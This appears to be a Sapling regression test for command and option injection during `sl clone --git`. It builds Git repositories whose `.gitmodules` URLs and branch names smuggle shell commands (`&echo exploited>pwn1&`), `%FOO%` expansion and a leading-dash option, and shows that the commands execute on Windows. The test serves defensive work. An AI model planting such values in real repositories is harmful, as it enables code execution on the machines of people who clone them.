#require git no-eden
#inprocess-hg-incompatible

Test Git subprocess execution during `sl clone --git`:
1. Positive control: nonstandard default branch and submodule source path with spaces.
2. `.gitmodules` quoted URL with shell metacharacters (S737264).
3. `.gitmodules` escaped-quote URL with shell metacharacters.
4. Remote default branch (`HEAD` symref) with Windows shell expansion syntax
(`%FOO%`), reaching `rungitnorepo` even with `git.submodules=False` and `-U`.
5. `.gitmodules` URL starting with `-` (option injection).
6. Windows batch-file `ui.git` wrapper.

Keep the test name and clone destinations short: the Windows test runner uses
the test name twice in the temporary path, before the nested Git store is added.
Out-of-process execution (`#inprocess-hg-incompatible`) is required so `sl`
exercises real `util.rawsystem()` instead of the in-process test shell.

  $ . $TESTDIR/git.sh

1. Positive control: clone a Git repository whose default branch is neither main
nor master and check out a submodule whose source path contains spaces.

  $ git init -q "sub src"
  $ echo submodule > "sub src/content"
  $ git -C "sub src" add content
  $ git -C "sub src" commit -qm submodule

  $ git init -q -b topic/next parent
  $ git -C parent clone --quiet --no-local "$TESTTMP/sub src" nested
  $ git -C parent submodule --quiet add "$TESTTMP/sub src" nested
  Adding existing repo at 'nested' to the index (?)
  $ git -C parent commit -qm parent

  $ sl clone --git -q "$TESTTMP/parent" c
  $ sl -R c log -r '. & remote/topic/next' -T '{desc}\n'
  parent
  $ cat c/nested/content
  submodule

2. `.gitmodules` quoted URL with shell metacharacters (S737264).
Create a valid Git repository (`git fsck --strict --full --no-dangling`) whose
`.gitmodules` URL is quoted in Git config syntax and contains `&...&`.

  $ git init -q -b main p1
  $ git -C p1 clone --quiet --no-local "$TESTTMP/sub src" sub
  $ git -C p1 submodule --quiet add "$TESTTMP/sub src" sub
  Adding existing repo at 'sub' to the index (?)
  $ cat > p1/.gitmodules <<'EOF'
  > [submodule "evil"]
  > 	path = sub
  > 	url = "&echo exploited>pwn1&"
  > EOF
  $ git -C p1 add .gitmodules
  $ git -C p1 commit -qm "quoted url"
  $ git -C p1 fsck --strict --full --no-dangling

  $ sl clone --git "$TESTTMP/p1" c1 > out1 2>&1
  [255]
  $ grep 'pulling submodule sub' out1 | head -n 1
  pulling submodule sub
#if windows
Bug: `rungitnorepo` invokes Git through `cmd.exe` with MSVCRT quoting, so the
embedded command in the quoted `.gitmodules` URL executes during `sl clone`.
  $ cat pwn1
  exploited
#else
  $ test ! -e pwn1
#endif

3. `.gitmodules` escaped-quote URL with shell metacharacters.
Even with Git-config unquoting (`git config --get`), `\"` unescapes to a
literal double quote (`https://x.invalid/"&echo exploited>pwn2&"`), so fixing
`.gitmodules` parsing alone would not prevent command execution while Git runs
through a shell.

  $ git init -q -b main p2
  $ git -C p2 clone --quiet --no-local "$TESTTMP/sub src" sub
  $ git -C p2 submodule --quiet add "$TESTTMP/sub src" sub
  Adding existing repo at 'sub' to the index (?)
  $ cat > p2/.gitmodules <<'EOF'
  > [submodule "evil"]
  > 	path = sub
  > 	url = https://x.invalid/\"&echo exploited>pwn2&\"
  > EOF
  $ git -C p2 add .gitmodules
  $ git -C p2 commit -qm "escaped quote url"
  $ git -C p2 fsck --strict --full --no-dangling

  $ sl clone --git "$TESTTMP/p2" c2 > out2 2>&1
  [255]
  $ grep 'pulling submodule sub' out2 | head -n 1
  pulling submodule sub
#if windows
Bug: `rungitnorepo` invokes Git through `cmd.exe`, so the embedded command in
the escaped-quote `.gitmodules` URL also executes during `sl clone`.
  $ cat pwn2
  exploited
#else
  $ test ! -e pwn2
#endif

4. Remote default branch (`HEAD` symref) with Windows shell expansion syntax
(`%FOO%`). Reaches `rungitnorepo` even with `git.submodules=False` and `-U`.

  $ git init -q -b "topic/%FOO%" p3
  $ echo hi > p3/f
  $ git -C p3 add f
  $ git -C p3 commit -qm init
  $ git -C p3 fsck --strict --full --no-dangling

  $ FOO=shell_expanded sl clone --git -q -U --config git.submodules=False "$TESTTMP/p3" c3
#if windows
Bug: `cmd.exe` expands `%FOO%` in the remote branch refspec even inside double
quotes, so Git fetches `refs/remotes/remote/topic/shell_expanded` instead of
the literal branch name.
  $ git --git-dir=c3/.sl/store/git for-each-ref --format='%(refname)'
  refs/remotes/remote/topic/shell_expanded
#else
  $ git --git-dir=c3/.sl/store/git for-each-ref --format='%(refname)'
  refs/remotes/remote/topic/%FOO%
#endif

5. `.gitmodules` URL starting with `-` (option injection).

  $ git init -q -b main p4
  $ git -C p4 clone --quiet --no-local "$TESTTMP/sub src" sub
  $ git -C p4 submodule --quiet add "$TESTTMP/sub src" sub
  Adding existing repo at 'sub' to the index (?)
  $ cat > p4/.gitmodules <<'EOF'
  > [submodule "opt"]
  > 	path = sub
  > 	url = --no-such-git-fetch-option
  > EOF
  $ git -C p4 add .gitmodules
  $ git -C p4 commit -qm "option url"

  $ sl clone --git "$TESTTMP/p4" c4 > out4 2>&1
  [255]
  $ grep 'pulling submodule sub' out4 | head -n 1
  pulling submodule sub
Bug: without `--` before the URL in `pullrefspecs`, Git parses the URL from
`.gitmodules` as a `git fetch` option.
  $ grep 'unknown option' out4 | head -n 1
  error: unknown option `no-such-git-fetch-option'

#if windows
6. Windows batch-file `ui.git` wrapper.
Even without `shell=True`, `CreateProcess` invokes `cmd.exe` for `.cmd`/`.bat`.

  $ rm -f pwn1
  $ cat > git.cmd <<'EOF'
  > @echo off
  > git.exe %*
  > EOF
  $ sl --config "ui.git=$TESTTMP/git.cmd" clone --git "$TESTTMP/p1" cb > outb 2>&1
  [255]
Bug: `ui.git` accepts a `.cmd` wrapper, and the embedded command executes.
  $ cat pwn1
  exploited
#endif
